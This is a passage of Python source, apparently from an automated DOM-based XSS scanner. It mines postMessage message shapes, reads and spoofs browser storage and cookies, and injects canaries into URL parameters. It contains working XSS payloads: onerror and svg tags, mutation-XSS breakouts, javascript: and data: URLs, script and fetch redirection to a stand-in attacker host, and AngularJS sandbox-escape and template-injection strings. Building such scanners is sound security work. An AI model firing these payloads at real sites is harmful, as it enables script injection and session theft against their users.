            h = (m.group(1) or m.group(2) or "").replace("\\", "").strip(".").lower()
            if h and h not in out and len(out) < limit:
                out.append(h)

    take(text)
    if page_text:
        for m in ORIGIN_IDENT_RE.finditer(text):
            ident = (m.group(1) or m.group(2) or m.group(3) or m.group(4) or "").split(".")[-1]
            if not ident or ident in ("origin", "location", "window", "self", "null"):
                continue
            for d in re.finditer(r"\b%s\s*[=:]\s*([^;\n]{1,400})" % re.escape(ident), page_text):
                take(d.group(1))
    return out


def msg_origins(url, hints=None):
    host = (urlsplit(url).hostname or "target").lower()
    out = ["https://xpars-origin.invalid", "https://%s.xpars-origin.invalid" % host,
           "https://xpars%s" % host]
    for h in hints or []:
        for og in ("https://%s.xpars-origin.invalid" % h, "https://xpars%s" % h):
            if og not in out:
                out.append(og)
    out = out[:9]
    plain = ["http" + og[5:] for og in out[1:]]
    return out + [og for og in plain if og not in out]


ATTACKER = "https://xpars-origin.invalid"
MSG_STD_KEYS = ("type", "data", "message", "text", "html", "url", "content")
MSG_SKIP_PROPS = frozenset((
    "data", "origin", "source", "length", "match", "includes", "indexOf", "startsWith",
    "endsWith", "search", "test", "parse", "stringify", "write", "writeln", "innerHTML",
    "outerHTML", "log", "debug", "warn", "error", "call", "apply", "bind", "prototype",
    "toString", "split", "join", "slice", "substr", "substring", "replace", "trim",
    "push", "pop", "forEach", "map", "filter", "keys", "values", "location", "href",
    "document", "window", "console", "body", "head", "getElementById", "querySelector",
    "createElement", "appendChild", "addEventListener", "removeEventListener", "target",
    "ports", "lastEventId", "preventDefault", "stopPropagation", "then", "catch", "JSON",
    "postMessage", "parent", "top", "self", "hostname", "protocol", "toLowerCase",
    "toUpperCase", "hasOwnProperty", "constructor", "eval", "setTimeout", "exec"))
MSG_PROP_RE = re.compile(r"\.\s*([A-Za-z_$][\w$]{0,30})\b(?!\s*\()")
MSG_KEY_RE = re.compile(r"""\[\s*["']([A-Za-z_$][\w$\-]{0,30})["']\s*\]""")
MSG_CMP_RE = re.compile(
    r"""([A-Za-z_$][\w$]{0,30})\s*(?:\]\s*)?(?:===?|!==?)\s*["']([^"'\n]{1,40})["']"""
    r"""|["']([^"'\n]{1,40})["']\s*(?:===?|!==?)\s*(?:[\w$.]+\.)?([A-Za-z_$][\w$]{0,30})\b""")
MSG_CASE_RE = re.compile(r"""\bcase\s+["']([^"'\n]{1,40})["']\s*:""")
MSG_SWITCH_RE = re.compile(r"\bswitch\s*\(\s*(?:[\w$.]+\.)?([A-Za-z_$][\w$]{0,30})\s*\)")
MSG_DENY_RE = re.compile(
    r"delete|remove|destroy|logout|log.?out|sign.?out|unsubscribe|deactivate|cancel|purchase"
    r"|checkout|buy|pay|transfer|submit|send|approve|reject|save|update|create|upload|reset"
    r"|revoke|sil|kaldir|cikis|gonder|onayla|iptal|kaydet|odeme", re.IGNORECASE)
MSG_SLOT = "\x00"
MSG_SHAPES_MAX = 10


def mine_msg_shapes(sources):
    text = "\n".join(sources or [])[:40000]
    if not text:
        return []
    props = []
    bare = re.sub(r"\"[^\"\n]*\"|'[^'\n]*'|/(?:\\.|[^/\n\\])+/[gimsuy]*", "''", text)
    for m in list(MSG_PROP_RE.finditer(bare)) + list(MSG_KEY_RE.finditer(text)):
        p = m.group(1)
        if p not in MSG_SKIP_PROPS and p not in props:
            props.append(p)
    pairs = []
    for m in MSG_CMP_RE.finditer(text):
        k, v = (m.group(1), m.group(2)) if m.group(1) else (m.group(4), m.group(3))
        if k and k not in ("origin", "typeof") and (k, v) not in pairs \
                and not MSG_DENY_RE.search(v):
            pairs.append((k, v))
    sw = [m.group(1) for m in MSG_SWITCH_RE.finditer(text)]
    for m in MSG_CASE_RE.finditer(text):
        if MSG_DENY_RE.search(m.group(1)):
            continue
        for k in (sw or ["type", "action"])[:2]:
            if (k, m.group(1)) not in pairs:
                pairs.append((k, m.group(1)))
    for m in MSG_NUM_RE.finditer(bare):
        k = m.group(1)
        v = {"true": True, "false": False}.get(m.group(2))
        if v is None:
            v = int(m.group(2))
        if k not in MSG_SKIP_PROPS and k not in ("typeof", "i", "j") and (k, v) not in pairs:
            pairs.append((k, v))
    keys = list(dict.fromkeys(props[:14] + list(MSG_STD_KEYS)))
    for k, _ in pairs:
        if k not in keys and k not in MSG_SKIP_PROPS:
            keys.append(k)
    extra = [k for k in keys if k not in MSG_STD_KEYS]
    chains = _msg_chains(bare)

    def nest(sh):
        for path in chains:
            cur = sh
            for i, k in enumerate(path):
                last = i == len(path) - 1
                if last:
                    if not isinstance(cur.get(k), dict):
                        cur[k] = sh.get(k, MSG_SLOT) if not isinstance(sh.get(k), dict) \
                            else MSG_SLOT
                else:
                    if not isinstance(cur.get(k), dict):
                        cur[k] = {}
                    cur = cur[k]
        return sh

    shapes = []
    for arr in _msg_arrays(text):
        shapes.append(arr)
    if extra:
        shapes.append(nest({k: MSG_SLOT for k in keys}))
    const = {}
    for k, v in pairs:
        const.setdefault(k, v)
    if len(const) >= 2:
        sh = {x: MSG_SLOT for x in keys}
        sh.update(const)
        sh = nest(sh)
        if sh not in shapes:
            shapes.append(sh)
    for k, v in pairs:
        sh = {x: MSG_SLOT for x in keys}
        sh[k] = v
        sh = nest(sh)
        if sh not in shapes:
            shapes.append(sh)
        if len(shapes) >= MSG_SHAPES_MAX:
            break
    return (_msg_strings(text) + shapes)[:MSG_SHAPES_MAX]


MSG_DELIM_RE = re.compile(
    r"\.(?:indexOf|lastIndexOf|split)\(\s*(['\"])([^A-Za-z0-9\s'\"\\]{1,3})\1")
MSG_HEAD_RE = re.compile(r"\.startsWith\(\s*(['\"])([^'\"\n]{1,24})\1")
MSG_WORD_RE = re.compile(
    r"(?:===?|\bcase)\s*(['\"])([A-Za-z][\w\-.]{1,24})\1"
    r"|(['\"])([A-Za-z][\w\-.]{1,24})\3\s*===?")
MSG_TYPE_WORDS = frozenset(("string", "object", "function", "undefined", "number", "boolean",
                            "symbol", "bigint"))
MSG_STRINGS_MAX = 5


def _msg_strings(text):
    delims = list(dict.fromkeys(m.group(2) for m in MSG_DELIM_RE.finditer(text)))
    heads = list(dict.fromkeys(m.group(2) for m in MSG_HEAD_RE.finditer(text)))
    words = []
    for m in MSG_WORD_RE.finditer(text):
        w = m.group(2) or m.group(4)
        if w not in words and w not in MSG_TYPE_WORDS and not MSG_DENY_RE.search(w):
            words.append(w)
    out = []
    for d in delims[:2]:
        for w in words[:3]:
            out.append(w + d + MSG_SLOT)
    for hd in heads[:2]:
        if not MSG_DENY_RE.search(hd):
            out.append(hd + MSG_SLOT)
    return out[:MSG_STRINGS_MAX]


HASH_PRE_RES = (
    re.compile(r"/\^#((?:[\w\-=:!]|\\/){1,24})[(\[.]"),
    re.compile(r"['\"]#([\w\-=:!/]{1,24})['\"]"),
    re.compile(r"hash[^;\n]{0,80}\.(?:startsWith|indexOf)\(\s*['\"]([\w\-=:!/]{2,24})['\"]"),
)
HASH_PRE_MAX = 3


def hash_prefixes(text):
    t = text or ""
    if "hash" not in t:
        return []
    out = []
    for rx in HASH_PRE_RES:
        for m in rx.finditer(t):
            p = m.group(1).replace("\\/", "/")
            if p and p not in out and not p.startswith("/") and not p.startswith("!/"):
                out.append(p)
    return out[:HASH_PRE_MAX]


MSG_NUM_RE = re.compile(r"([A-Za-z_$][\w$]{0,30})\s*(?:\]\s*)?===?\s*(\d{1,6}|true|false)\b")
MSG_ROOT_RE = re.compile(
    r"(?:var|let|const)\s+([A-Za-z_$][\w$]{0,30})\s*=\s*(?:JSON\s*\.\s*parse\s*\(\s*)?"
    r"(?:[A-Za-z_$][\w$]*\s*\.\s*data\b|(?:window\s*\.\s*)?name\b)")
MSG_IDX_LIT_RE = re.compile(r"""\[\s*(\d)\s*\]\s*===?\s*["']([^"'\n]{1,60})["']""")
MSG_IDX_RE = re.compile(r"\[\s*(\d)\s*\]")
MSG_CHAIN_MAX = 6


def _msg_chains(bare):
    roots = [r"[A-Za-z_$][\w$]*\s*\.\s*data"]
    for m in MSG_ROOT_RE.finditer(bare):
        roots.append(r"(?<![\w$.])" + re.escape(m.group(1)))
    out = []
    for root in roots:
        for m in re.finditer(root + r"((?:\s*\.\s*[A-Za-z_$][\w$]{0,30}){2,4})(\s*\()?", bare):
            path = [x.strip() for x in m.group(1).split(".") if x.strip()]
            if m.group(2):
                path = path[:-1]
            while path and path[-1] in MSG_SKIP_PROPS:
                path = path[:-1]
            if len(path) >= 2 and not any(p in MSG_SKIP_PROPS for p in path) \
                    and path not in out:
                out.append(path)
            if len(out) >= MSG_CHAIN_MAX:
                return out
    return out


def _msg_arrays(text):
    idx = [int(m.group(1)) for m in MSG_IDX_RE.finditer(text)]
    if not idx or ("isArray" not in text and len(set(idx)) < 2):
        return []
    n = min(max(idx) + 1, 6)
    lits = {}
    for m in MSG_IDX_LIT_RE.finditer(text):
        if re.search(r"typeof\s+[\w$.]*$", text[max(0, m.start() - 40):m.start()]):
            continue
        if MSG_DENY_RE.search(m.group(2)) and not MSG_NOTICE_RE.search(m.group(2)):
            return []
        lits.setdefault(int(m.group(1)), m.group(2))
    return [[lits.get(i, MSG_SLOT) for i in range(n)]]


MSG_NOTICE_RE = re.compile(
    r"(?:done|complete[d]?|finished|success|ready|loaded|result|response|status|closed"
    r"|bitti|tamam|hazir|sonuc|durum|yuklendi)$", re.IGNORECASE)


def msg_denied(sources):
    text = "\n".join(sources or [])[:40000]
    out = []
    for rx, g in ((MSG_IDX_LIT_RE, 2), (MSG_CASE_RE, 1)):
        for m in rx.finditer(text):
            v = m.group(g)
            if MSG_DENY_RE.search(v) and not MSG_NOTICE_RE.search(v) and v not in out:
                out.append(v)
    for m in MSG_CMP_RE.finditer(text):
        v = m.group(2) if m.group(1) else m.group(3)
        if v and MSG_DENY_RE.search(v) and v not in out:
            out.append(v)
    return out[:6]


def fill_shape(shape, value):
    if shape == MSG_SLOT:
        return value
    if isinstance(shape, str) and MSG_SLOT in shape:
        return shape.replace(MSG_SLOT, value if isinstance(value, str) else json.dumps(value))
    if isinstance(shape, dict):
        return {k: fill_shape(v, value) for k, v in shape.items()}
    if isinstance(shape, list):
        return [fill_shape(v, value) for v in shape]
    return shape


NAME_JSON_RE = re.compile(r"JSON\s*\.\s*parse\s*\(\s*(?:window\s*\.\s*|self\s*\.\s*)?name\b")
NAME_SHAPES_MAX = 4


def name_shapes(text):
    t = text or ""
    segs = []
    low = t.lower()
    for m in NAME_JSON_RE.finditer(t):
        a = max(0, m.start() - 300)
        b = m.end() + 900
        op = low.rfind("<script", 0, m.start())
        if op >= 0:
            gt = low.find(">", op)
            if 0 <= gt < m.start():
                a = max(a, gt + 1)
        cl = low.find("</script", m.end())
        if cl >= 0:
            b = min(b, cl)
        segs.append(t[a:b])
        if len(segs) >= 3:
            break
    if not segs:
        return []
    return mine_msg_shapes(segs)[:NAME_SHAPES_MAX]


STORE_INFO_JS = r"""
() => {
  const out = {l: [], e: [], c: [], cread: false, text: '', srcs: []};
  try { const x = window.__xts || {}; out.l = (x.l || []).slice(); out.e = (x.e || []).slice();
        out.cread = !!x.c; } catch (e) {}
  try { for (const k of Object.keys(localStorage)) if (out.l.indexOf(k) < 0) out.l.push(k); } catch (e) {}
  try { for (const k of Object.keys(sessionStorage)) if (out.e.indexOf(k) < 0) out.e.push(k); } catch (e) {}
  out.vals = {l: {}, e: {}};
  try { for (const k of out.l.slice(0, 40)) { const v = localStorage.getItem(k);
        if (typeof v === 'string' && v.length <= 4000) out.vals.l[k] = v; } } catch (e) {}
  try { for (const k of out.e.slice(0, 40)) { const v = sessionStorage.getItem(k);
        if (typeof v === 'string' && v.length <= 4000) out.vals.e[k] = v; } } catch (e) {}
  try { for (const p of (document.cookie || '').split(/;\s*/)) { const n = p.split('=')[0];
        if (n && out.c.indexOf(n) < 0) out.c.push(n); } } catch (e) {}
  try {
    let t = '';
    for (const s of document.scripts) {
      if (s.src) { if (out.srcs.length < 40) out.srcs.push(s.src); }
      else if (t.length < 120000) t += (s.textContent || '') + '\n';
    }
    out.text = t.slice(0, 120000);
  } catch (e) {}
  return out;
}
"""
STORE_METHODS = ("getItem", "setItem", "removeItem", "clear", "key", "length")
STORE_PROP_RE = re.compile(
    r"""\b(local|session)Storage\s*(?:\.\s*(?:getItem\s*\(\s*["']([^"'\n]{1,60})["']"""
    r"""|([A-Za-z_$][\w$]*))|\[\s*["']([^"'\n]{1,60})["']\s*\])""")
COOKIE_NAME_RE = re.compile(r"""[cC]ookie[\w$]*\s*\(\s*["']([\w.\-]{1,60})["']""")
CALL_ARG_RE = re.compile(r"""[\w$\])]\s*\(\s*["']([A-Za-z_][\w.\-]{1,40})["']\s*[,)]""")
STORE_KEYS_MAX = 25
COOKIE_KEYS_MAX = 60


def store_keys(info, texts=()):
    info = info or {}
    out = {"l": [], "e": [], "c": []}
    for kind in ("l", "e", "c"):
        for k in info.get(kind) or []:
            if isinstance(k, str) and k and k not in out[kind]:
                out[kind].append(k)
    blob = "\n".join([info.get("text") or ""] + [t for t in texts if t])
    for m in STORE_PROP_RE.finditer(blob):
        kind = "l" if m.group(1) == "local" else "e"
        k = m.group(2) or m.group(3) or m.group(4)
        if k and k not in STORE_METHODS and k not in out[kind]:
            out[kind].append(k)
    if info.get("cread") or "cookie" in blob.lower():
        for m in COOKIE_NAME_RE.finditer(blob):
            if m.group(1) not in out["c"]:
                out["c"].append(m.group(1))
    if info.get("cread"):
        for m in CALL_ARG_RE.finditer(blob):
            if len(out["c"]) >= COOKIE_KEYS_MAX:
                break
            if m.group(1) not in out["c"]:
                out["c"].append(m.group(1))
    if not info.get("cread") and "cookie" not in blob.lower():
        out["c"] = []
    return {k: v[:(COOKIE_KEYS_MAX if k == "c" else STORE_KEYS_MAX)] for k, v in out.items()}


STORE_JS = r"""
(S) => {
  const own = (o, k) => Object.prototype.hasOwnProperty.call(o, k);
  const wrap = (prop, kind) => {
    try {
      const real = window[prop];
      const vals = S[kind] || {};
      if (!Object.keys(vals).length) return;
      const px = new Proxy(real, {
        get(t, k) {
          if (k === 'getItem') return function (n) {
            n = String(n); return own(vals, n) ? vals[n] : t.getItem(n); };
          if (typeof k === 'string' && own(vals, k)) return vals[k];
          const v = Reflect.get(t, k);
          return (typeof v === 'function') ? v.bind(t) : v;
        },
        set(t, k, v) { try { t.setItem(k, v); } catch (e) {} return true; },
        has(t, k) { return (typeof k === 'string' && own(vals, k)) || Reflect.has(t, k); },
        deleteProperty(t, k) { try { t.removeItem(k); } catch (e) {} return true; }
      });
      Object.defineProperty(window, prop, {get: () => px, configurable: true});
    } catch (e) {}
  };
  wrap('localStorage', 'l');
  wrap('sessionStorage', 'e');
  try {
    const cv = S.c || {};
    if (Object.keys(cv).length) {
      const d = Object.getOwnPropertyDescriptor(Document.prototype, 'cookie');
      Object.defineProperty(document, 'cookie', {
        get() {
          let parts = [];
          try { const r = d.get.call(document); parts = r ? r.split(/;\s*/) : []; } catch (e) {}
          const keep = parts.filter((p) => !own(cv, p.split('=')[0]));
          for (const k in cv) keep.unshift(k + '=' + cv[k]);
          return keep.join('; ');
        },
        set(v) { try { d.set.call(document, v); } catch (e) {} }, configurable: true});
    }
  } catch (e) {}
}
"""


JSON_PROP_RE = re.compile(r"\.\s*([A-Za-z_$][\w$]{0,30})\b(?!\s*\()")
JSON_NEAR = 160


def json_props(text, limit=30):
    out = []
    bare = re.sub(r"\"[^\"\n]*\"|'[^'\n]*'", "''", (text or "")[:400000])
    for m in JSON_PROP_RE.finditer(bare):
        p = m.group(1)
        if p not in MSG_SKIP_PROPS and p not in out:
            out.append(p)
            if len(out) >= limit:
                break
    return out


def _json_leaves(v, depth=0):
    if isinstance(v, str):
        return MSG_SLOT
    if depth < 6 and isinstance(v, dict):
        return {k: _json_leaves(x, depth + 1) for k, x in list(v.items())[:60]}
    if depth < 6 and isinstance(v, list):
        return [_json_leaves(x, depth + 1) for x in v[:20]] or [MSG_SLOT]
    return v


def store_template(current, props, info, kind, name):
    if isinstance(current, str) and current[:1] in "{[":
        try:
            tpl = _json_leaves(json.loads(current))
            if json.dumps(MSG_SLOT)[1:-1] in json.dumps(tpl):
                return tpl
        except Exception:
            pass
    blob = (info or {}).get("text") or ""
    i = blob.find(name)
    while i >= 0:
        if "JSON.parse" in blob[max(0, i - JSON_NEAR):i + JSON_NEAR]:
            return {p: MSG_SLOT for p in (props or ["value"])}
        i = blob.find(name, i + 1)
    return None


def _fill(tpl, value):
    if tpl == MSG_SLOT:
        return value
    if isinstance(tpl, dict):
        return {k: _fill(v, value) for k, v in tpl.items()}
    if isinstance(tpl, list):
        return [_fill(v, value) for v in tpl]
    return tpl


def store_value(tpl, value):
    if tpl is None:
        return value
    return json.dumps(_fill(tpl, value))


def store_script(spec):
    return "(%s)(%s);" % (STORE_JS.strip(), json.dumps(spec))


MSG_RAW_JS = (
    "(items)=>{for(const [v,og] of items){try{window.dispatchEvent(new MessageEvent("
    "'message',{data:v,origin:og,source:window}));}catch(e){}}}")
ATTACKER_HOST = "xpars-origin.invalid"
ATTACKER_ANY_RE = re.compile(r"^https?://(?:[^/?#]*[.@])?xpars-origin\.invalid(?::\d+)?(?:[/?#]|$)")
ATTACKER_JS_RE = re.compile(r"^https?://(?:[^/?#]*[.@])?xpars-origin\.invalid(?::\d+)?/"
                            r"[^#]*?(xq[0-9a-f]{6,24}qx)")
SCRIPT_URL_SINKS = ("src", "setAttribute:src", "setAttribute:href", "import")
FETCH_SINKS = ("fetch", "xhr.open")


FETCH_KEYS = ("html", "content", "body", "message", "text", "title", "data", "result",
              "description", "name", "value", "error", "msg")


def _fill_strings(v, value, depth=0):
    if depth > 6:
        return value
    if isinstance(v, dict):
        return {k: _fill_strings(x, value, depth + 1) for k, x in list(v.items())[:60]}
    if isinstance(v, list):
        return [_fill_strings(x, value, depth + 1) for x in v[:5]] or [value]
    if isinstance(v, str) or v is None:
        return value
    return v


def fetch_json(orig, props, value):
    obj = _fill_strings(orig, value) if isinstance(orig, (dict, list)) and orig else {}
    if isinstance(obj, dict):
        for k in list(props or [])[:30] + list(FETCH_KEYS):
            obj.setdefault(k, value)
    return json.dumps(obj)


def attacker_page(target):
    return ("<!doctype html><html><head><meta name=referrer content=unsafe-url></head>"
            "<body><script>location.href=%s;</script></body></html>" % json.dumps(target))


def attacker_js(url, rtype="script"):
    m = ATTACKER_JS_RE.match(url or "")
    if not m:
        return None
    if rtype == "script":
        return "application/javascript", "alert(/%s/.source)" % m.group(1)
    if rtype in ("fetch", "xhr"):
        return "text/html", "<img src=x onerror=alert(/%s/.source)>" % m.group(1)
    return None


def payload_family(sink):
    if sink in FETCH_SINKS:
        return "fetch"
    if sink == "base.href":
        return "base"
    if sink in SCRIPT_URL_SINKS:
        return "script"
    return ""


PARSE_ERRORS = ("is not valid JSON", "Unexpected token", "Unexpected end of JSON",
                "JSON.parse", "Unexpected non-whitespace")


def parse_error(sink, snippet):
    return sink == "pageerror" and any(x in (snippet or "") for x in PARSE_ERRORS)


def sink_class(sink):
    if sink in HTML_SINKS:
        return "html"
    if sink in JS_SINKS:
        return "js"
    return "url"


SELECTOR_ERROR = "unrecognized expression"


def selector_error(sink, snippet):
    return sink == "pageerror" and SELECTOR_ERROR in (snippet or "")


def attr_only(q, a):
    return "%sonmouseover=%s%s%sonfocus=%s%s%sonclick=%s%s%sautofocus/x=%s" % (
        q, q, a, q, q, a, q, q, a, q, q)


def exploit_payloads(sink, snippet, canary, m, aq=None):
    a = "alert(/%s/.source)" % m
    if selector_error(sink, snippet):
        return ["<img src=x onerror=%s>" % a, "<svg onload=%s>" % a]
    cls = sink_class(sink)
    if cls == "url":
        out = ["javascript:%s" % a, "javascript:%s//" % a,
               "data:text/javascript,%s" % a]
        h = ATTACKER_HOST
        if sink in FETCH_SINKS:
            return ["//%s/%s.html" % (h, m), "https://%s/%s.html" % (h, m),
                    "/%s/%s.html" % (h, m), ".%s/%s.html?" % (h, m), "@%s/%s.html?" % (h, m)]
        if sink == "base.href":
            return ["//%s/%s/" % (h, m), "https://%s/%s/" % (h, m)]
        if sink in SCRIPT_URL_SINKS:
            out += ["//%s/%s.js" % (ATTACKER_HOST, m), "/%s/%s.js" % (ATTACKER_HOST, m),
                    ".%s/%s.js?" % (ATTACKER_HOST, m), "@%s/%s.js?" % (ATTACKER_HOST, m),
                    "1&callback=%s&jsonp=%s&cb=%s#" % (a, a, a)]
        return out
    if cls == "js":
        out = [a, "';%s//" % a, '";%s//' % a, "'-%s-'" % a, '"-%s-"' % a, "-%s-" % a,
               "`-%s-`" % a]
        return out
    out = ["<img src=x onerror=%s>" % a, "<svg onload=%s>" % a,
           "<noscript><p title=\"</noscript><img src=x onerror=%s>\">" % a,
           "x<noscript><!--</noscript><img src=x onerror=%s>--></noscript>" % a,
           "<svg></p><title><a id=\"</title><img src=x onerror=%s>\">" % a,
           "<form><math><mtext></form><img src=x onerror=%s>" % a]
    i = (snippet or "").find(canary)
    pre = snippet[:i] if i >= 0 else ""
    lt = pre.rfind("<")
    gt = pre.rfind(">")
    if aq in ('"', "'") and not lt > gt:
        out.insert(0, attr_only(aq, a))
        out.insert(0, "%s><img src=x onerror=%s>" % (aq, a))
    if lt > gt:
        seg = pre[lt:]
        q = aq if aq in ('"', "'") else (
            '"' if seg.count('"') % 2 == 1 else ("'" if seg.count("'") % 2 == 1 else ""))
        if q:
            out.insert(0, attr_only(q, a))
            out.insert(0, "%s><img src=x onerror=%s>" % (q, a))
        if re.search(r"(?:href|src|action|formaction)\s*=\s*[\"']?$", seg, re.IGNORECASE):
            out.insert(0, "javascript:%s" % a)
        if re.match(r"<script\b", seg, re.IGNORECASE):
            q = '"' if seg.count('"') % 2 == 1 else ("'" if seg.count("'") % 2 == 1 else "")
            out.insert(0, "%s></script><img src=x onerror=%s>" % (q, a))
            if re.search(r"\bsrc\s*=\s*[\"']?$", seg, re.IGNORECASE):
                out.insert(0, "data:text/javascript,%s" % a)
                out.insert(0, "https://%s/%s.js" % (ATTACKER_HOST, m))
    low = pre.lower()
    for tag in ("textarea", "title", "noscript", "style", "xmp"):
        if low.rfind("<" + tag) > low.rfind("</" + tag):
            out.insert(0, "</%s><img src=x onerror=%s>" % (tag, a))
    return out


MSG_JS = (
    "(items)=>{for(const [s,o,og] of items){"
    "const d=(v)=>{try{window.dispatchEvent(new MessageEvent('message',"
    "{data:v,origin:og,source:window}));}catch(e){}};"
    "if(s!==null)d(s);if(o!==null){d({type:o,data:o,message:o,text:o,html:o,url:o,content:o});"
    "d(JSON.stringify({type:o,data:o,message:o,text:o,html:o,url:o,content:o}));}}}")


CSTI_PAYLOADS = (
    "{{constructor.constructor('alert(/%s/.source)')()}}",
    "{{$on.constructor('alert(/%s/.source)')()}}",
    "{{_c.constructor('alert(/%s/.source)')()}}",
    "{{_openBlock.constructor('alert(/%s/.source)')()}}",
    "{{$el.ownerDocument.defaultView.alert(/%s/.source)}}",
    "{{x={'y':''.constructor.prototype};x['y'].charAt=[].join;$eval('x=alert(/%s/.source)');}}",
)

NG_ESCAPES = (
    "constructor.constructor('alert(/%s/.source)')()",
    "a='constructor';b={};a.sub.call.call(b[a].getOwnPropertyDescriptor("
    "b[a].getPrototypeOf(a.sub),a).value,0,'alert(/%s/.source)')()",
    "(_=''.sub).call.call({}[$='constructor'].getOwnPropertyDescriptor("
    "_.__proto__,$).value,0,'alert(/%s/.source)')()",
    "'a'.constructor.prototype.charAt=''.valueOf;$eval(\"x='\\\"+(y='alert(/%s/\\\\u002esource)')"
    "+eval(y)+\\\"'\");",
    "'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(/%s/.source)//');",
    "'a'.constructor.prototype.charAt=[].join;$eval('x=alert(/%s/.source)');",
    "x={'y':''.constructor.prototype};x['y'].charAt=[].join;$eval('x=alert(/%s/.source)');",
    "c=''.sub.call;b=''.sub.bind;a=''.sub.apply;c.$apply=$apply;c.$eval=b;op=$root.$$phase;"
    "$root.$$phase=null;od=$root.$digest;$root.$digest=({}).toString;C=c.$apply(c);"
    "$root.$$phase=op;$root.$digest=od;B=C(b,c,b);$evalAsync(\"astNode=pop();"
    "astNode.type='UnaryExpression';astNode.operator='(window.X?void0:(window.X=true,"
    "alert(/%s/.source)))+';astNode.argument={type:'Identifier',name:'foo'};\");"
    "m1=B($$asyncQueue.pop().expression,null,$root);m2=B(C,null,m1);[].push.apply=m2;"
    "a=''.sub;$eval('a(b.c)');[].push.apply=a;",
)


def csti_payloads(m, bare=False, wrap=("{{", "}}")):
    if bare:
        return [e % m for e in NG_ESCAPES]
    out = [t % m for t in CSTI_PAYLOADS]
    if tuple(wrap) != ("{{", "}}"):
        out = [wrap[0] + t[2:-2] + wrap[1] for t in out]
    for e in NG_ESCAPES:
        p = wrap[0] + (e % m) + wrap[1]
        if p not in out:
            out.append(p)
    return out


def records(vals, console_lines):
    out = []
    seen = set()
    for v in list(vals or []):
        if isinstance(v, dict):
            out.append(v)
    for line in console_lines or []:
        if not line.startswith("__xt:"):
            continue
        try:
            out.append(json.loads(line[5:]))
        except Exception:
            continue
    uniq = []
    for r in out:
        k = (r.get("sink"), r.get("val"))
        if k in seen:
            continue
        seen.add(k)
        uniq.append(r)
    return uniq


TRAV_PREFIX_RE = re.compile(r"^(?:\.{0,2}/)?(?:[\w\-.]+/)*$")


def hits_from(plan, recs, nav_urls, errors, target):
    hits = []
    seen = set()
    placed = {}
    try:
        tp = urlsplit(target)
        origin = "%s://%s" % (tp.scheme, tp.netloc)
    except ValueError:
        origin = "\x00"
    for r in recs:
        sink = r.get("sink") or ""
        val = r.get("val") or ""
        cls = sink_class(sink)
        found = [(val.find(c), c, src) for c, src in plan.canaries.items() if c in val]
        if not found:
            continue
        found.sort()
        if cls == "url":
            for src in plan.whole(val):
                k = (sink, src)
                if k not in seen:
                    seen.add(k)
                    hits.append({"sink": sink, "source": src, "snippet": val,
                                 "canary": found[0][1], "phase": r.get("ph") or "auto",
                                 "whole": True})
            if r.get("lead", 1) != 0:
                pre = val[:found[0][0]]
                if pre.startswith(origin + "/"):
                    pre = pre[len(origin):]
                if (sink in SCRIPT_URL_SINKS or sink in FETCH_SINKS) and pre.endswith("/") \
                        and TRAV_PREFIX_RE.match(pre):
                    k = (sink, found[0][2])
                    if k not in seen:
                        seen.add(k)
                        hits.append({"sink": sink, "source": found[0][2], "snippet": val,
                                     "canary": found[0][1], "phase": r.get("ph") or "auto",
                                     "trav": pre})
                continue
        groups = {}
        for pos, c, src in found:
            groups.setdefault(src[0], (pos, c, src))
        anchor = min(r.get("pos") or 0, 120)
        if r.get("x"):
            groups = {g: v for g, v in groups.items() if v[0] == anchor}
        for pos, c, src in sorted(groups.values()):
            k = (sink, src)
            aq = r.get("aq") if pos == anchor else None
            if k in seen:
                old = placed.get(k)
                if aq and old is not None and not old.get("aq"):
                    old.update({"aq": aq, "snippet": val, "canary": c})
                continue
            seen.add(k)
            hit = {"sink": sink, "source": src, "snippet": val, "canary": c,
                   "phase": r.get("ph") or "auto"}
            if aq:
                hit["aq"] = aq
            placed[k] = hit
            hits.append(hit)
    tbase = target.split("#")[0]
    for u in nav_urls or []:
        ub = u.split("#")[0]
        if ub == tbase or u.startswith("about:"):
            continue
        sp = urlsplit(u)
        head = (sp.netloc or "") + (sp.path or "")
        whole = plan.whole(head)
        if sp.netloc and sp.netloc != urlsplit(tbase).netloc and plan.which(u):
            for kind, raw in (("h", getattr(plan, "last_frag", "")),
                              ("s", getattr(plan, "last_query", ""))):
                lead = unquote(raw or "").split("://", 1)[-1].lstrip("/")
                if lead.startswith(sp.netloc) and (kind, "#" if kind == "h" else "?") not in whole:
                    whole.append((kind, "#" if kind == "h" else "?"))
        for src in whole:
            k = ("location", src)
            if k not in seen:
                seen.add(k)
                hits.append({"sink": "location", "source": src, "snippet": u[:200],
                             "canary": "", "whole": True})
        for src in plan.which(head):
            k = ("location", src)
            if k in seen:
                continue
            seen.add(k)
            canary = next((c for c, s in plan.canaries.items() if s == src and c in u), "")
            hits.append({"sink": "location", "source": src, "snippet": u[:200],
                         "canary": canary})
    for e in errors or []:
        for src in plan.which(e):
            k = ("pageerror", src)
            if k in seen:
                continue
            seen.add(k)
            canary = next((c for c, s in plan.canaries.items() if s == src and c in e), "")
            hits.append({"sink": "pageerror", "source": src, "snippet": e[:200],
                         "canary": canary})
    return hits


def inject_url(url, source, payload):
    kind, name = source
    base, _, frag = url.partition("#")
    parts = urlsplit(base)
    if kind == "q":
        try:
            pairs = parse_qsl(parts.query, keep_blank_values=True)
        except Exception:
            pairs = []
        pairs = [(k, v) for k, v in pairs if k != name] + [(name, payload)]
        q = urlencode(pairs, quote_via=quote, safe="")
        return urlunsplit((parts.scheme, parts.netloc, parts.path, q, frag))
    if kind == "f":
        route, _, fq = frag.partition("?")
        try:
            pairs = parse_qsl(fq, keep_blank_values=True)
        except Exception:
            pairs = []
        pairs = [(k, v) for k, v in pairs if k != name] + [(name, payload)]
        return urlunsplit((parts.scheme, parts.netloc, parts.path, parts.query,
                           route + "?" + urlencode(pairs, quote_via=quote, safe="")))
    if kind == "h":
        pre = str(name)[1:] if str(name).startswith("#") else ""
        return urlunsplit((parts.scheme, parts.netloc, parts.path, parts.query,
                           pre + payload))
    if kind == "s":
        return urlunsplit((parts.scheme, parts.netloc, parts.path,
                           quote(payload, safe="/:()'!*,;=?@$~[]{}|^\\&+."), frag))
    if kind == "k":
        return urlunsplit((parts.scheme, parts.netloc, parts.path, parts.query,
                           "%s=%s" % (quote(name, safe=""), frag_quote(payload))))
    if kind == "p":
        return path_url(url, payload)
    return url
